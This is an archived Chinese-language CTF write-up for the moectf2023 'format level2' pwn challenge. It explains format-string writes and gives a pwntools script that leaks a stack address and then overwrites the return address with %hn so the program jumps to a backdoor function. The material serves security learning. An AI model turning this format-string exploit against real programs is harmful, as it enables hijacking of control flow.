---
title: moectf2023 - format level2
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/26/format_level2
published_at: '2023-09-26'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:7fccd895d1dda2612ae64743eea3bf1f45861f72996c85a3ec824a9e6c6f6046
---

> **原文标题**：moectf2023 - format level2
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/26/format_level2>
> **发布日期**：2023-09-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`format_level2`, NX on, PIE off, Canary on, RELRO full
ghidra分析为32位程序

## 解题思路

这次打龙不能拿到flag了，但是后门函数还在，可以考虑通过写入返回地址，
跳转到后门函数处输出flag

前置知识：
%n -> `int_32 *`; %hn -> `int_16 *`; %hhn -> `int_8 *`
%n只能修改输入的字符串中存在的值
可以通过%??d来控制已打印字符的数量

查看源代码，发现后门函数地址和返回地址差2个字节，可以采用%hn
首先talk，找到返回地址，然后再talk，将后门函数写到返回地址里实现攻击

## EXPLOIT

```iseeu
from pwn import *
sh = remote('localhost', 42673)

# payload 1
sh.sendline(b'3') # talk with dragon
sh.sendline(b'%14$p') # leak rbp value to get ret after shifting

ret = int(sh.recvuntil(b'\nBut', True)[-10:], 16) - 0x68 + 0x4c # ignore '\nBut' to get pure addr, and shift addr to ret

# payload 2
sh.sendline(b'3') # talk with dragon
sh.sendline(p32(ret) + b'%37651d%7$hn') # ret占4，0x9317 == 37651 + 4

sh.interactive()
```

Done.
